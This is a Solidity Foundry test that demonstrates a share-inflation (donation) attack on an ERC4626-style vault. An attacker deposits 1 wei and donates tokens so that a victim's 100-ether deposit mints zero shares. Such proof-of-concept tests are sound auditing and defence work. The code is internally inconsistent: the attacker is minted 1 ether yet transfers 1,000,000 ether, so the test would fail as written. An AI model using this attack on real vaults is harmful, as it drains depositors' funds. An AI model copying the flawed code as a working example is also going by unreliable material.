// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

contract InflationAttackTest is Test {
    MockERC20 token;
    ERC4626Inflation vault;

    address attacker = address(1);
    address victim = address(2);

    function setUp() public {
        token = new MockERC20();
        vault = new ERC4626Inflation(address(token));

        token.mint(attacker, 1 ether);
        token.mint(victim, 100 ether);

        vm.startPrank(attacker);
        token.transfer(address(vault), 0); // ensure deployed
        vm.stopPrank();
    }

    function test_inflation_attack() public {
        vm.startPrank(attacker);
        vault.deposit(1);
        token.transfer(address(vault), 1_000_000 ether);
        vm.stopPrank();

        vm.startPrank(victim);
        vault.deposit(100 ether);
        vm.stopPrank();

        assertEq(vault.balanceOf(victim), 0); // victim rekt
    }
}

